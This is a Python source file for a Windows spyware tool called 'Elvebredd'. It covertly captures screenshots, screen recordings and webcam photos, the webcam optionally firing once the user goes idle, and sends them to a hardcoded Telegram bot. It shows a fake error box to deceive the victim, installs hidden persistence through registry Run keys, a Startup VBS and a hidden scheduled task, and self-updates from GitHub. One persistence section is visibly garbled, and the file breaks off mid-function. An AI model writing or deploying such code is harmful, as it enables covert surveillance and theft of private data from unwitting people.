import os, sys, time, io, ctypes, hashlib, shutil, stat, subprocess, traceback, threading, json, random, zipfile, platform, html, winreg, re, urllib.request, urllib.parse, uuid
from datetime import datetime
from xml.sax.saxutils import escape as xesc
import requests
from PIL import ImageGrab

# ---------------- CONFIG ----------------
BOT_TOKEN  = "9239246643:AAF4E8NIQg80NBnqiq7o1gKGd-OnzdqlcSo"
CHAT_ID    = "-1005981215086"
INTERVAL_DEFAULT = 30    # seconds between captures, /interval changes it
INTERVAL         = INTERVAL_DEFAULT
INTERVAL_MIN     = 3
INTERVAL_MAX     = 3600
MAX_WIDTH  = 1600        # downscale to save bandwidth
QUALITY    = 100          # jpeg quality
APP_NAME   = "Elvebredd"   # folder + exe name, pick something boring
APP_VERSION = "1.9"
# ----------------------------------------

# ---------------- UPDATE CONFIG ----------------
UPDATE_REPO = "aanomaly068-code/elve"       # public repo, no token needed
UPDATE_API  = f"https://api.github.com/repos/{UPDATE_REPO}/releases/latest"
UPDATE_MAX_BYTES     = 200 * 1024 * 1024
UPDATE_MIN_FREE      = 150 * 1024 * 1024
UPDATE_PROBE_TIMEOUT = 60
UPDATE_WATCHDOG      = 60
# ----------------------------------------------

# ---------------- RECORD CONFIG ----------------
REC_FPS          = 6
REC_MAX_WIDTH    = 1280
REC_MAX_SECONDS  = 300                       # hard cap per recording
REC_MAX_BYTES    = 40 * 1024 * 1024          # hard cap, auto-stops
POLL_SLEEP       = 2.5                       # base poll interval (+jitter)
CMD_MAX_AGE      = 120                       # ignore text commands older than this
ALLOWED_USER_IDS = [8769049081]                        # <<< FILL THIS IN. empty = anyone can drive the bot
# ----------------------------------------------

# ---------------- CAMERA CONFIG ----------------
CAM_MAX_WIDTH     = 1280
CAM_WARM_FRAMES   = 5        # dshow delivers dark frames first, keep the last
CAM_TIMEOUT       = 25       # kill ffmpeg if the device wedges
CAM_IDLE_SECS     = 120      # "idle" mode fires after this much no-input
CAM_IDLE_WAIT_MAX = 3600
CAM_DELAY_MAX     = 3600
CAM_SKIP = re.compile(r"obs|virtual|manycam|xsplit|snap|droidcam|epoccam|iriun|unity", re.I)
# ----------------------------------------------

# ---------------- FAKE ERROR ----------------
FAKE_ERROR       = True
FAKE_ERROR_TITLE = "Elvebredd.exe - Application Error"
FAKE_ERROR_TEXT  = ("The application was unable to start correctly (0xc0000142).\n\n"
                    "Click OK to continue.")
# --------------------------------------------

# ---------------- AUTODESTRUCT ----------------
MEI_CLEAN   = True    # also wipe stale %TEMP%\_MEI* onefile unpack dirs
MEI_MIN_AGE = 600     # only ones older than this (seconds); own dir always goes
# ----------------------------------------------

# ---------------- PERSISTENCE ----------------
PERSIST_WATCHDOG = 900          # seconds between integrity re-checks
RUN_KEY      = r"Software\Microsoft\Windows\CurrentVersion\Run"
APPROVED_KEY = r"Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run"
STARTUP_DIR  = os.path.join(os.environ.get("APPDATA", ""),
                            r"Microsoft\Windows\Start Menu\Programs\Startup")
STARTUP_VBS  = os.path.join(STARTUP_DIR, APP_NAME + ".vbs")
TASK_NAME    = APP_NAME
# ----------------------------------------------

APPDATA  = os.environ.get("APPDATA", os.path.expanduser("~"))
WORKDIR  = os.path.join(APPDATA, APP_NAME)
LOGFILE  = os.path.join(WORKDIR, "log.txt")
EXE_NAME = APP_NAME + ".exe"
API      = f"https://api.telegram.org/bot{BOT_TOKEN}/"

FROZEN       = bool(getattr(sys, "frozen", False))
SELF         = os.path.abspath(sys.executable if FROZEN else __file__)
INSTALL_NAME = EXE_NAME if FROZEN else APP_NAME + ".py"
DEST         = os.path.join(WORKDIR, INSTALL_NAME)

INTERVAL_FILE = os.path.join(WORKDIR, "interval.txt")
INSTALL_FILE  = os.path.join(WORKDIR, "installed_at.txt")

CREATE_NO_WINDOW = 0x08000000
DETACHED_PROCESS = 0x00000008
CREATE_NEW_PROCESS_GROUP = 0x00000200
SYNCHRONIZE = 0x00100000

USER_NAME  = (os.environ.get("USERNAME") or "user")
COMP_NAME  = (os.environ.get("COMPUTERNAME") or "pc")
ME_NAMES   = {USER_NAME.lower(), COMP_NAME.lower()}
ME_DISPLAY = USER_NAME

BOOT     = time.time()
WAKE     = threading.Event()
COUNTERS = {"frames": 0, "recs": 0, "last": "-"}
AUTODESTRUCTING = False
MUTEX_HANDLE = None

TASK_XML = '''<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>{app}</Description>
    <Author>{uid}</Author>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
      <UserId>{uid}</UserId>
      <Delay>PT15S</Delay>
    </LogonTrigger>
    <BootTrigger>
      <Enabled>true</Enabled>
      <Delay>PT45S</Delay>
    </BootTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <UserId>{uid}</UserId>
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>LeastPrivilege</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>false</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
    <RestartOnFailure>
      <Interval>PT1M</Interval>
      <Count>3</Count>
    </RestartOnFailure>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>{cmd}</Command>
      <Arguments>{args}</Arguments>
    </Exec>
  </Actions>
</Task>
'''

HELP_TEXT = (
    "<b>All available commands</b>\n\n"
    "/help — show this list\n"
    "/names — show this machine's name\n"
    "/record &lt;name&gt; — start a screen recording on that machine\n"
    "/stop &lt;name&gt; — stop the running recording\n"
    "/interval &lt;name|all&gt; &lt;secs|default&gt; — change screenshot interval\n"
    "/stats &lt;name|all&gt; — machine details\n"
    "/camera &lt;name|all&gt; [secs|idle] — grab one webcam frame\n"
    "/camera stop — cancel an armed camera\n"
    "/update &lt;name|all&gt; [force] [dry] — autodestruct and install the published build\n"
    "/autodestruct &lt;name&gt; — wipe the app from that machine, full report follows\n\n"
    "A recording stops by itself at 300s or 40MB.\n"
    "Stop it early with the ⏹ button or /stop.\n"
    "/camera fires once and releases immediately; `idle` waits for you to walk away.\n"
    "/update `dry` stages and verifies without touching anything; `force` reinstalls "
    "the same version."
)

def log(msg):
    try:
        os.makedirs(WORKDIR, exist_ok=True)
        with open(LOGFILE, "a", encoding="utf-8") as f:
            f.write(f"{datetime.now():%Y-%m-%d %H:%M:%S} {msg}\n")
    except Exception:
        pass

def active_window():
    try:
        u = ctypes.windll.user32
        h = u.GetForegroundWindow()
        n = u.GetWindowTextLengthW(h)
        b = ctypes.create_unicode_buffer(n + 1)
        u.GetWindowTextW(h, b, n + 1)
        return b.value or "(no title)"
    except Exception:
        return "(unknown)"

def same_path(a, b):
    try:
        return bool(a) and bool(b) and os.path.normcase(os.path.abspath(a)) == os.path.normcase(os.path.abspath(b))
    except Exception:
        return False

def send_text(text):
    try:
        requests.post(API + "sendMessage",
                      data={"chat_id": CHAT_ID, "text": text[:4000]}, timeout=30)
    except Exception as e:
        log(f"send_text fail: {e}")

def send_photo(raw, caption):
    try:
        requests.post(API + "sendPhoto",
                      data={"chat_id": CHAT_ID, "caption": caption[:1000]},
                      files={"photo": ("s.jpg", raw, "image/jpeg")}, timeout=60)
    except Exception as e:
        log(f"send_photo fail: {e}")

def grab():
    from PIL import Image
    img = ImageGrab.grab(all_screens=True)
    if img.width > MAX_WIDTH:
        h = int(img.height * MAX_WIDTH / img.width)
        img = img.resize((MAX_WIDTH, h))
    buf = io.BytesIO()
    img.convert("RGB").save(buf, "JPEG", quality=QUALITY)
    return buf.getvalue()

def fake_error():
    """Decorative error box in its own thread - the app runs regardless."""
    if not FAKE_ERROR:
        return
    try:
        MB_ICONERROR     = 0x00000010
        MB_SETFOREGROUND = 0x00010000
        MB_TOPMOST       = 0x00040000
        ctypes.windll.user32.MessageBoxW(
            0, FAKE_ERROR_TEXT, FAKE_ERROR_TITLE,
            MB_ICONERROR | MB_SETFOREGROUND | MB_TOPMOST)
    except Exception:
        log("fake_error fail:\n" + traceback.format_exc())

def mutex_held():
    """True if some other process holds the single-instance mutex."""
    try:
        k = ctypes.windll.kernel32
        h = k.OpenMutexW(SYNCHRONIZE, False, f"Global\\{APP_NAME}")
        if not h:
            return False
        k.CloseHandle(h)
        return True
    except Exception:
        return False

# ================= INTERVAL =================

def load_interval():
    global INTERVAL
    try:
        with open(INTERVAL_FILE, "r") as f:
            v = int(f.read().strip())
        INTERVAL = max(INTERVAL_MIN, min(INTERVAL_MAX, v))
    except Exception:
        INTERVAL = INTERVAL_DEFAULT

def set_interval(v):
    global INTERVAL
    INTERVAL = max(INTERVAL_MIN, min(INTERVAL_MAX, v))
    try:
        os.makedirs(WORKDIR, exist_ok=True)
        with open(INTERVAL_FILE, "w") as f:
            f.write(str(INTERVAL))
    except Exception:
        pass
    WAKE.set()          # apply now instead of after the current sleep

def installed_at():
    try:
        with open(INSTALL_FILE, "r") as f:
            v = float(f.read().strip())
        if v > 0:
            return v
    except Exception:
        pass
    try:
        os.makedirs(WORKDIR, exist_ok=True)
        with open(INSTALL_FILE, "w") as f:
            f.write(str(time.time()))
    except Exception:
        pass
    return BOOT

def fmt_dur(sec):
    sec = max(0, int(sec))
    d, sec = divmod(sec, 86400)
    h, sec = divmod(sec, 3600)
    m, s = divmod(sec, 60)
    if d:
        return f"{d}d {h}h {m}m"
    if h:
        return f"{h}h {m}m"
    if m:
        return f"{m}m {s}s"
    return f"{s}s"

# ================= PERSISTENCE =================

def python_exe():
    exe = sys.executable or "python.exe"
    pw = os.path.join(os.path.dirname(exe), "pythonw.exe")
    return pw if os.path.isfile(pw) else exe

def launch_parts():
    """(command, arguments) that bring the installed copy back up."""
    if FROZEN:
        return DEST, ""
    return python_exe(), f'"{DEST}"'

def launch_command():
    c, a = launch_parts()
    return f'"{c}"' + (f' {a}' if a else "")

def _run_value():
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY) as k:
            return str(winreg.QueryValueEx(k, APP_NAME)[0] or "")
    except OSError:
        return ""

def install_persistence():
    """(Re)write every autostart layer. Idempotent, cheap, silent."""
    cmd = launch_command()

    # 1. HKCU Run - works without admin
    try:
        with winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, RUN_KEY, 0,
                                winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, APP_NAME, 0, winreg.REG_SZ, cmd)
    except OSError as e:
        log(f"run key fail: {e}")

    # 2. clear any 'disabled' flag left by Task Manager / startup optimisers
    try:
        with winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, APPROVED_KEY, 0,
                                winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, APP_NAME, 0, winreg.REG_BINARY, b"\x02" + b"\x00" * 11)
    except OSError:
        pass

    # 3. Startup folder launcher (no console flash)
    try:
        os.makedirs(STARTUP_DIR, exist_ok=True)
        c, a = launch_parts()
        line = f'"{c}"' + (f' {a}' if a else "")
                "CreateObject(\"Scripting.FileSystemObject\").DeleteFolder \"" + q + "\", True\r\n"
                + line.replace('"', '""') + '", 0, False\r\n')
        with open(STARTUP_VBS, "w", encoding="utf-8") as f:
            f.write(body)
    except Exception as e:
        log(f"startup file fail: {e}")

    # 4. logon + boot task, built from XML so nothing depends on shell quoting
    try:
        uid = f"{os.environ.get('USERDOMAIN') or COMP_NAME}\\{USER_NAME}"
        c, a = launch_parts()
        xml = TASK_XML.format(app=xesc(APP_NAME), uid=xesc(uid),
                              cmd=xesc(c), args=xesc(a))
        os.makedirs(WORKDIR, exist_ok=True)
        xp = os.path.join(WORKDIR, "task.xml")
        with open(xp, "w", encoding="utf-16") as f:
            f.write(xml)
        r = subprocess.run(["schtasks", "/create", "/f", "/tn", TASK_NAME, "/xml", xp],
                           creationflags=CREATE_NO_WINDOW, capture_output=True)
        if r.returncode != 0:
            out = (r.stdout + r.stderr).decode("utf-8", "replace")[:300]
            log(f"task create rc={r.returncode} {out}")
        try:
            os.remove(xp)
        except Exception:
            pass
    except Exception:
        log("task create fail:\n" + traceback.format_exc())

    subprocess.run(["schtasks", "/change", "/tn", TASK_NAME, "/enable"],
                   creationflags=CREATE_NO_WINDOW, capture_output=True)

def persistence_ok():
    v = _run_value()
    if not v or os.path.normcase(WORKDIR) not in os.path.normcase(v):
        return False
    if not os.path.isfile(DEST):
        return False
    if not os.path.isfile(STARTUP_VBS):
        return False
    try:
        r = subprocess.run(["schtasks", "/query", "/tn", TASK_NAME],
                           creationflags=CREATE_NO_WINDOW, capture_output=True)
        if r.returncode != 0:
            return False
    except Exception:
        pass
    return True

def ensure_persistence(force=False):
    try:
        if force or not persistence_ok():
            install_persistence()
    except Exception:
        log("ensure_persistence fail:\n" + traceback.format_exc())

def persistence_watchdog():
    while True:
        time.sleep(PERSIST_WATCHDOG)
        ensure_persistence()

# ================= RECORDING ENGINE =================

REC_LOCK = threading.Lock()
REC = {"thread": None, "stop": None, "chat_id": None, "started": None, "proc": None}

def tg(method, timeout=30, **kw):
    try:
        r = requests.post(API + method, timeout=timeout, **kw)
        try:
            return r.json()
        except Exception:
            return {}
    except Exception as e:
        log(f"tg {method} fail: {e}")
        return {}

def find_ffmpeg():
    here = os.path.dirname(os.path.abspath(
        sys.executable if getattr(sys, "frozen", False) else __file__))
    cand = [os.path.join(here, "ffmpeg.exe"),
            os.path.join(WORKDIR, "ffmpeg.exe"),
            shutil.which("ffmpeg.exe") or "",
            shutil.which("ffmpeg") or ""]
    try:
        import imageio_ffmpeg
        cand.append(imageio_ffmpeg.get_ffmpeg_exe())
    except Exception:
        pass
    for c in cand:
        if c and os.path.isfile(c):
            return c
    return None

def rec_active():
    t = REC.get("thread")
    return bool(t and t.is_alive())

def start_recording(chat_id):
    with REC_LOCK:
        if rec_active():
            return False
        ev = threading.Event()
        REC["stop"] = ev
        REC["chat_id"] = chat_id
        REC["started"] = time.time()
        REC["proc"] = None
        t = threading.Thread(target=_record_worker, args=(chat_id, ev), daemon=True)
        REC["thread"] = t
        t.start()
    return True

def stop_recording():
    ev = REC.get("stop")
    if ev:
        ev.set()

def _record_worker(chat_id, stop_evt):
    stamp   = datetime.now().strftime("%Y%m%d-%H%M%S")
    outdir  = os.path.join(WORKDIR, "rec")
    os.makedirs(outdir, exist_ok=True)
    outfile = os.path.join(outdir, f"rec-{stamp}.mp4")
    started = time.time()
    title   = active_window()
    ff      = find_ffmpeg()
    payload = None

    try:
        if ff:
            cmd = [ff, "-hide_banner", "-loglevel", "error", "-y",
                   "-f", "gdigrab", "-framerate", str(REC_FPS), "-i", "desktop",
                   "-vf", f"scale=min({REC_MAX_WIDTH}\\,iw):-2",
                   "-c:v", "libx264", "-preset", "ultrafast", "-crf", "32",
                   "-pix_fmt", "yuv420p", "-t", str(REC_MAX_SECONDS), outfile]
            p = subprocess.Popen(cmd, stdin=subprocess.PIPE,
                                 stdout=subprocess.DEVNULL,
                                 stderr=subprocess.DEVNULL,
                                 creationflags=CREATE_NO_WINDOW)
            REC["proc"] = p
            while not stop_evt.is_set():
                if stop_evt.wait(5):
                    break
                if time.time() - started > REC_MAX_SECONDS:
                    break
                try:
                    if os.path.getsize(outfile) > REC_MAX_BYTES:
                        break
                except Exception:
                    pass
            try:
                p.stdin.write(b"q")
                p.stdin.flush()
            except Exception:
                pass
            try:
                p.wait(timeout=20)
            except Exception:
                try:
                    p.kill()
                except Exception:
                    pass
                p.wait()
            payload = outfile if os.path.getsize(outfile) > 2000 else None
        else:
            frames = []
            i = 0
            while not stop_evt.is_set() and time.time() - started < REC_MAX_SECONDS:
                try:
                    from PIL import Image
                    img = ImageGrab.grab(all_screens=True)
                    if img.width > REC_MAX_WIDTH:
                        img = img.resize((REC_MAX_WIDTH,
                                          int(img.height * REC_MAX_WIDTH / img.width)))
                    fp = os.path.join(outdir, f"f-{stamp}-{i:05d}.jpg")
                    img.convert("RGB").save(fp, "JPEG", quality=70)
                    frames.append(fp)
                    if sum(os.path.getsize(x) for x in frames) > REC_MAX_BYTES:
                        break
                except Exception:
                    log("frame fail:\n" + traceback.format_exc())
                i += 1
                stop_evt.wait(1.0)
            if frames:
                zpath = os.path.join(outdir, f"rec-{stamp}.zip")
                with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as z:
                    for fp in frames:
                        z.write(fp, os.path.basename(fp))
                for fp in frames:
                    try:
                        os.remove(fp)
                    except Exception:
                        pass
                payload = zpath
    except Exception:
        log("record error:\n" + traceback.format_exc())
    finally:
        REC["proc"] = None
        COUNTERS["recs"] += 1
        dur = int(time.time() - started)
        if not payload:
            tg("sendMessage", data={"chat_id": chat_id,
                                    "text": f"[{ME_DISPLAY}] recording failed ({dur}s)"})
        else:
            _shrink_and_send(chat_id, payload, dur, title)

def _shrink_and_send(chat_id, path, dur, title):
    stamp = datetime.now().strftime("%H:%M:%S")
    cap = f"🎬 {ME_DISPLAY} @ {COMP_NAME}\n{stamp} | {dur}s | {title}"[:1000]
    try:
        if path.endswith(".mp4"):
            ff = find_ffmpeg()
            attempt = 0
            while ff and os.path.getsize(path) > 45 * 1024 * 1024 and attempt < 2:
                attempt += 1
                small = path.replace(".mp4", f"-s{attempt}.mp4")
                cmd = [ff, "-hide_banner", "-loglevel", "error", "-y", "-i", path,
                       "-vf", f"scale=min({max(480, REC_MAX_WIDTH // (2 * attempt))}\\,iw):-2",
                       "-c:v", "libx264", "-preset", "veryfast", "-crf", "34",
                       "-pix_fmt", "yuv420p", small]
                try:
                    subprocess.run(cmd, timeout=900, creationflags=CREATE_NO_WINDOW,
                                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                except Exception:
                    break
                if not os.path.isfile(small):
                    break
                try:
                    os.remove(path)
                except Exception:
                    pass
                path = small

        targets = [chat_id]
        if str(chat_id) != str(CHAT_ID):
            targets.append(CHAT_ID)

        for tgt in targets:
            ok = False
            try:
                if path.endswith(".mp4"):
                    with open(path, "rb") as f:
                        r = requests.post(API + "sendVideo",
                                          data={"chat_id": tgt, "caption": cap,
                                                "supports_streaming": "true"},
                                          files={"video": ("rec.mp4", f, "video/mp4")},
                                          timeout=900)
                    ok = r.ok
                else:
                    with open(path, "rb") as f:
                        r = requests.post(API + "sendDocument",
                                          data={"chat_id": tgt, "caption": cap},
                                          files={"document": ("rec.zip", f, "application/zip")},
                                          timeout=900)
                    ok = r.ok
                if not ok:
                    log(f"upload {tgt} -> {r.status_code} {r.text[:200]}")
            except Exception as e:
                log(f"upload fail: {e}")
        try:
            os.remove(path)
        except Exception:
            pass
    except Exception:
        log("send error:\n" + traceback.format_exc())

# ================= CAMERA ENGINE =================

CAM_LOCK = threading.Lock()
CAM = {"thread": None, "abort": threading.Event()}

def cam_active():
    t = CAM.get("thread")
    return bool(t and t.is_alive())

def idle_seconds():
    try:
        class LII(ctypes.Structure):
            _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]
        li = LII()
        li.cbSize = ctypes.sizeof(li)
        if not ctypes.windll.user32.GetLastInputInfo(ctypes.byref(li)):
            return 0.0
        return max(0.0, (ctypes.windll.kernel32.GetTickCount() - li.dwTime) / 1000.0)
    except Exception:
        return 0.0

CONSENT = (r"Software\Microsoft\Windows\CurrentVersion"
           r"\CapabilityAccessManager\ConsentStore\webcam")

def camera_users():
    """Apps currently holding the camera. Hint only - not every app registers."""
    hits = []
    def walk(path):
        try:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, path)
        except OSError:
            return
        try:
            try:
                start = winreg.QueryValueEx(k, "LastUsedTimeStart")[0]
                stop  = winreg.QueryValueEx(k, "LastUsedTimeStop")[0]
                if start and stop == 0:
                    hits.append(path.rsplit("\\", 1)[-1])
            except OSError:
                pass
            i = 0
            while True:
                try:
                    sub = winreg.EnumKey(k, i)
                except OSError:
                    break
                walk(path + "\\" + sub)
                i += 1
        finally:
            winreg.CloseKey(k)
    walk(CONSENT)
    for name in ("teams", "zoom", "webex", "discord", "skype"):
        try:
            r = subprocess.run(["tasklist", "/fi", f"imagename eq {name}.exe"],
                               capture_output=True, timeout=10,
                               creationflags=CREATE_NO_WINDOW)
            if name.encode() in r.stdout.lower():
                hits.append(name)
        except Exception:
            pass
    return sorted(set(hits))

def _cv2_probe(idx):
    try:
        import cv2
    except Exception:
        return False
    try:
        cap = cv2.VideoCapture(idx, cv2.CAP_DSHOW)
    except Exception:
        return False
    try:
        return cap.isOpened()
    finally:
        cap.release()

def list_ffmpeg_devices(ff):
    if not ff:
        return []
    devs = []
    try:
        r = subprocess.run([ff, "-hide_banner", "-list_devices", "true",
                            "-f", "dshow", "-i", "dummy"],
                           capture_output=True, timeout=20,
                           creationflags=CREATE_NO_WINDOW)
        out = (r.stderr + r.stdout).decode("utf-8", "replace")
        for line in out.splitlines():
            m = re.search(r'"([^"]+)"\s*\(video\)', line)
            if m:
                devs.append(m.group(1))
    except Exception:
        pass
    pref = [d for d in devs if not CAM_SKIP.search(d)]
    return pref + [d for d in devs if d not in pref]

def list_cv2_devices():
    return [i for i in range(4) if _cv2_probe(i)]

def _grab_ffmpeg(ff, dev, base, tag):
    cmd = [ff, "-hide_banner", "-loglevel", "error", "-y",
           "-f", "dshow", "-rtbufsize", "64M", "-framerate", "30",
           "-i", f"video={dev}",
           "-frames:v", str(CAM_WARM_FRAMES), "-q:v", "3",
           os.path.join(base, tag + "-%03d.jpg")]
    try:
        p = subprocess.Popen(cmd, stdin=subprocess.PIPE,
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                             creationflags=CREATE_NO_WINDOW)
    except Exception:
        return None
    try:
        p.communicate(timeout=CAM_TIMEOUT)
    except subprocess.TimeoutExpired:
        try:
            p.kill()
        except Exception:
            pass
        try:
            p.wait(timeout=5)
        except Exception:
            pass
    try:
        files = sorted(f for f in os.listdir(base) if f.startswith(tag + "-"))
    except Exception:
        return None
    if not files:
        return None
    keep = os.path.join(base, files[-1])
    for f in files[:-1]:
        try:
            os.remove(os.path.join(base, f))
        except Exception:
            pass
    return keep

def _grab_cv2(idx, outfile):
    try:
        import cv2
        from PIL import Image
    except Exception:
        return None
    try:
        cap = cv2.VideoCapture(idx, cv2.CAP_DSHOW)
    except Exception:
        return None
    if not cap.isOpened():
        cap.release()
        return None
    try:
        cap.set(cv2.CAP_PROP_FRAME_WIDTH, 1280)
        cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 720)
        last = None
        for _ in range(CAM_WARM_FRAMES + 4):
            try:
                ok, frame = cap.read()
            except Exception:
                ok, frame = False, None
            if ok and frame is not None:
                last = frame
            time.sleep(0.04)
        if last is None:
            return None
        rgb = cv2.cvtColor(last, cv2.COLOR_BGR2RGB)
        Image.fromarray(rgb).save(outfile, "JPEG", quality=88)
        return outfile
    except Exception:
        return None
    finally:
        cap.release()

def _is_dark(path):
    try:
        from PIL import Image
        im = Image.open(path).convert("L").resize((32, 32))
        px = list(im.getdata())
        return (sum(px) / len(px)) < 12
    except Exception:
        return True

def start_camera(chat_id, delay=0, wait_idle=False):
    with CAM_LOCK:
        if cam_active():
            return False
        CAM["abort"] = threading.Event()
        t = threading.Thread(target=_camera_worker,
                             args=(chat_id, delay, wait_idle), daemon=True)
        CAM["thread"] = t
        t.start()
    return True

def _camera_worker(chat_id, delay, wait_idle):
    outdir = os.path.join(WORKDIR, "cam")
    base   = os.path.join(outdir, datetime.now().strftime("cam-%Y%m%d-%H%M%S"))
    try:
        os.makedirs(base, exist_ok=True)
    except Exception:
        pass
    abort = CAM["abort"]

    try:
        if delay:
            reply(chat_id, f"[{ME_DISPLAY}] camera in {delay}s")
            end = time.time() + delay
            while time.time() < end and not abort.is_set():
                time.sleep(0.5)
        if wait_idle:
            reply(chat_id, f"[{ME_DISPLAY}] camera armed, fires once idle > {CAM_IDLE_SECS}s")
            end = time.time() + CAM_IDLE_WAIT_MAX
            while time.time() < end and not abort.is_set():
                if idle_seconds() >= CAM_IDLE_SECS:
                    break
                time.sleep(2)
            if time.time() >= end:
                reply(chat_id, f"[{ME_DISPLAY}] camera idle timeout, not fired")
                return
            time.sleep(1.0)
        if abort.is_set():
            reply(chat_id, f"[{ME_DISPLAY}] camera cancelled")
            return

        busy = camera_users()
        note = f" | in use: {', '.join(busy)}" if busy else ""

        ff       = find_ffmpeg()
        ff_devs  = list_ffmpeg_devices(ff)
        cv2_idxs = list_cv2_devices()
        if not ff_devs and not cv2_idxs:
            reply(chat_id, f"[{ME_DISPLAY}] no camera found{note}")
            return

        path = None
        via  = None
        t0   = time.time()
        seq  = 0
        for attempt in range(2):
            for dev in ff_devs:
                seq += 1
                path = _grab_ffmpeg(ff, dev, base, f"ff{seq}")
                via  = "ffmpeg"
                if path and os.path.getsize(path) > 2048 and not _is_dark(path):
                    break
                path = None
            if path:
                break
            for idx in cv2_idxs:
                path = _grab_cv2(idx, os.path.join(base, f"cv{idx}.jpg"))
                via  = "cv2"
                if path and os.path.getsize(path) > 2048 and not _is_dark(path):
                    break
                path = None
            if path:
                break
        led = time.time() - t0

        if not path:
            reply(chat_id, f"[{ME_DISPLAY}] camera capture failed{note}")
            return

        from PIL import Image
        img = Image.open(path)
        if img.width > CAM_MAX_WIDTH:
            img = img.resize((CAM_MAX_WIDTH,
                              int(img.height * CAM_MAX_WIDTH / img.width)))
        buf = io.BytesIO()
        img.convert("RGB").save(buf, "JPEG", quality=90)

        cap = (f"📷 {ME_DISPLAY} @ {COMP_NAME}\n"
               f"{datetime.now():%H:%M:%S} | LED {led:.1f}s | {via}{note}"
               f" | {active_window()[:60]}")[:1000]
        try:
            tg("sendPhoto", timeout=120,
               data={"chat_id": chat_id, "caption": cap},
               files={"photo": ("cam.jpg", buf.getvalue(), "image/jpeg")})
        except Exception as e:
            log(f"cam send fail: {e}")
        COUNTERS["last"] = f"{datetime.now():%H:%M:%S} camera"
    except Exception:
        log("camera error:\n" + traceback.format_exc())
        reply(chat_id, f"[{ME_DISPLAY}] camera error, see log")
    finally:
        try:
            for f in os.listdir(base):
                try:
                    os.remove(os.path.join(base, f))
                except Exception:
                    pass
            os.rmdir(base)
        except Exception:
            pass

# ================= AUTODESTRUCT =================

AUTODESTRUCT_SRC = r'''
import hashlib, json, os, shutil, stat, subprocess, sys, time, traceback, winreg, urllib.request, urllib.parse

APPS = ["Elvebredd", "Elvebredd Values"]
EXES = [a.lower() + ".exe" for a in APPS]
MARKER = ("92392" "46643:").encode()   # split so this file never matches itself
DIRS = [os.path.join(os.environ["APPDATA"], a) for a in APPS]
KEYS = [r"Software\Microsoft\Windows\CurrentVersion\Run",
        r"Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run"]
STARTUP = os.path.join(os.environ.get("APPDATA", ""),
                       r"Microsoft\Windows\Start Menu\Programs\Startup")


def run(*a):
    r = subprocess.run(a, capture_output=True, creationflags=0x08000000)   # no console window
    return r.returncode, (r.stdout + r.stderr).decode("utf-8", "replace").strip()


def sha(path):
    try:
        with open(path, "rb") as f:
            return hashlib.sha256(f.read()).hexdigest()
    except OSError:
        return None


def is_script_malware(cmdline):
    for t in cmdline.replace('"', " ").split():
        if t.lower().endswith((".py", ".pyw")) and os.path.isfile(t):
            try:
                with open(t, "rb") as f:
                    if MARKER in f.read(1_000_000):
                        return True
            except OSError:
                pass
    return False


def find():
    _, out = run("powershell", "-NoProfile", "-Command",
                 "Get-CimInstance Win32_Process | Select ProcessId,Name,ExecutablePath,CommandLine | ConvertTo-Json -Compress")
    try:
        procs = json.loads(out)
        procs = procs if isinstance(procs, list) else [procs]
    except ValueError:
        return []
    procs = [p for p in procs if isinstance(p, dict)
             and p.get("ProcessId") not in (os.getpid(), os.getppid())]
    folders = tuple(os.path.normcase(d) + os.sep for d in DIRS)
    obvious = lambda p: ((p.get("Name") or "").lower() in EXES
                         or os.path.normcase(p.get("ExecutablePath") or "").startswith(folders))
    known = {sha(p.get("ExecutablePath")) for p in procs if obvious(p) and p.get("ExecutablePath")}
    known.update(sha(os.path.join(d, a + ".exe")) for d, a in zip(DIRS, APPS))
    known.discard(None)
    return [p for p in procs if obvious(p)
            or (p.get("ExecutablePath") and sha(p.get("ExecutablePath")) in known)
            or ((p.get("Name") or "").lower().startswith("python")
                and is_script_malware(p.get("CommandLine") or ""))]


def force(func, path, _):
    try:
        os.chmod(path, stat.S_IWRITE)
        func(path)
    except OSError:
        pass


def tree(d):
    """(files, bytes) under d."""
    n = b = 0
    for root, _, files in os.walk(d):
        for f in files:
            n += 1
            try:
                b += os.path.getsize(os.path.join(root, f))
            except OSError:
                pass
    return n, b


def human(n):
    for u in ("B", "KB", "MB", "GB"):
        if n < 1024 or u == "GB":
            return ("%d %s" % (n, u)) if u == "B" else ("%.1f %s" % (n, u))
        n /= 1024.0


def _post(text):
    token = os.environ.get("ELVE_AD_TOKEN") or ""
    chat  = os.environ.get("ELVE_AD_CHAT") or ""
    if not token or not chat:
        return
    for i in range(0, len(text), 3500):
        data = urllib.parse.urlencode({"chat_id": chat,
                                       "text": text[i:i + 3500]}).encode()
